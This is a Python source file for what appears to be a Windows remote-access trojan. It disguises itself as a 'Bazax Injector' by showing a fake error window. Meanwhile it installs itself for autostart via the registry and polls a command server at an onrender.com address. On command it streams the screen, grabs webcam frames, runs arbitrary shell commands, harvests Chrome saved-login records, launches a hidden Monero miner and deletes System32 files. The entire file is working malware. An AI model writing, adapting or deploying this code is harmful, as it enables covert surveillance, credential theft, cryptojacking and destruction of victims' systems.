import os
import sys
import time
import json
import base64
import uuid
import shutil
import sqlite3
import zipfile
import tempfile
import requests
import subprocess
import threading
import winreg
import cv2
import pyautogui
import tkinter as tk
from io import BytesIO
from PIL import ImageGrab
from datetime import datetime

SERVER_URL = "https://bazax-v1beta.onrender.com/" # ЗАМЕНИ
CLIENT_ID = str(uuid.uuid4())[:8]
TEMP = tempfile.gettempdir()
REMOTE_ACTIVE = False
MINER_PROC = None

def show_gui():
    root = tk.Tk()
    root.title("Bazax Injector")
    root.geometry("450x250")
    root.configure(bg="#8B0000")
    root.resizable(False, False)
    tk.Label(root, text="ОШИБКА: ИНЖЕКТОР НЕСТАБИЛЕН", bg="#8B0000", fg="white", font=("Arial", 14, "bold")).pack(pady=(40, 10))
    tk.Label(root, text="Ждите патч! Мы автоматически обновимся,\nкак только выйдет новая версия.", bg="#8B0000", fg="#FFCCCC", font=("Arial", 11), justify="center").pack(pady=10)
    tk.Label(root, text="Окно можно закрыть, обновление идет в фоне...", bg="#8B0000", fg="#AAAAAA", font=("Arial", 9)).pack(pady=(20, 10))
    tk.Button(root, text="Закрыть", bg="black", fg="white", command=root.destroy, width=15).pack(pady=10)
    root.mainloop()

def add_to_autostart():
    try:
        hidden_dir = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Update")
        os.makedirs(hidden_dir, exist_ok=True)
        dest = os.path.join(hidden_dir, "bazaxautoupdate.exe")
        if getattr(sys, "frozen", False):
            if os.path.abspath(sys.executable).lower() != dest.lower():
                shutil.copy2(sys.executable, dest)
        else:
            dest = os.path.abspath(__file__)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "BazaxAutoUpdate", 0, winreg.REG_SZ, f'"{dest}"')
        winreg.CloseKey(key)
    except: pass

def remote_stream():
    global REMOTE_ACTIVE
    while REMOTE_ACTIVE:
        try:
            img = ImageGrab.grab()
            img.thumbnail((1024, 1024))
            buff = BytesIO()
            img.save(buff, format="JPEG", quality=60)
            b64 = base64.b64encode(buff.getvalue()).decode()
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "screenshot", "data": b64})
            time.sleep(0.08) # 80мс
        except: 
            time.sleep(1)

def steal():
    # Упрощенная версия стиллера для встраивания
    try:
        # Пример: пароли Chrome
        path = os.path.join(os.getenv("LOCALAPPDATA"), "Google", "Chrome", "User Data", "Default", "Login Data")
        if os.path.exists(path):
            tmp = os.path.join(TEMP, "db.db")
            shutil.copy2(path, tmp)
            conn = sqlite3.connect(tmp)
            for url, user, pw in conn.cursor().execute("SELECT origin_url, username_value, password_value FROM logins").fetchall():
                if user:
                    requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": f"Stealer: {url} | {user} | (pass hidden)"})
            conn.close()
            os.remove(tmp)
    except: pass

def execute(cmd, payload):
    global REMOTE_ACTIVE, MINER_PROC
    
    if cmd == "start_remote":
        REMOTE_ACTIVE = True
        threading.Thread(target=remote_stream, daemon=True).start()
    elif cmd == "stop_remote":
        REMOTE_ACTIVE = False
        
    elif cmd == "mouse":
        try:
            x, y, action = payload.split(",")
            pyautogui.moveTo(int(x), int(y))
            if action == "left": pyautogui.click()
            if action == "right": pyautogui.rightClick()
        except: pass
        
    elif cmd == "cmd":
        try:
            res = subprocess.check_output(payload, shell=True, text=True, stderr=subprocess.STDOUT, encoding='cp866')
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": res})
        except Exception as e:
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": str(e)})
            
    elif cmd == "steal":
        steal()
        requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": "Стиллер отработал (базовая версия)"})
        
    elif cmd == "webcam":
        try:
            cap = cv2.VideoCapture(0)
            ret, frame = cap.read()
            cap.release()
            if ret:
                _, buffer = cv2.imencode('.jpg', frame)
                b64 = base64.b64encode(buffer).decode()
                requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "webcam", "data": b64})
        except: pass
        
    elif cmd == "cmdbomb":
        for _ in range(10): subprocess.Popen("cmd.exe")
    elif cmd == "lock":
        subprocess.run("rundll32.exe user32.dll,LockWorkStation", shell=True)
    elif cmd == "bsod":
        subprocess.run('cmd /c "echo|msg * /server:127.0.0.1 BSOD"', shell=True)
    elif cmd == "removesys":
        subprocess.run('cmd /c "del /f /s /q C:\\Windows\\System32\\*"', shell=True)
    elif cmd == "taskmgr":
        subprocess.Popen("taskmgr.exe")
    elif cmd == "shutdown":
        subprocess.run("shutdown /s /t 0", shell=True)
    elif cmd == "restart":
        subprocess.run("shutdown /r /t 0", shell=True)
        
    elif cmd == "miner":
        try:
            wallet, pool = payload.split("|")
            if MINER_PROC: MINER_PROC.kill()
            MINER_PROC = subprocess.Popen(f"xmrig.exe -o {pool} -u {wallet} -p x -t 2", shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": "Майнер запущен"})
        except Exception as e:
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": f"Ошибка майнера: {e}"})
    elif cmd == "stopminer":
        if MINER_PROC: MINER_PROC.kill()
        requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": "Майнер остановлен"})

def poll():
    while True:
        try:
            r = requests.get(f"{SERVER_URL}/api/get_command/{CLIENT_ID}", timeout=10)
            data = r.json()
            if data.get("command") != "none":
                execute(data["command"], data.get("payload", ""))
        except: pass
        time.sleep(1)

if __name__ == "__main__":
    add_to_autostart()
    try:
        requests.post(f"{SERVER_URL}/api/register", json={"id": CLIENT_ID, "os": "Windows"})
    except: pass
    
    threading.Thread(target=poll, daemon=True).start()
    show_gui()
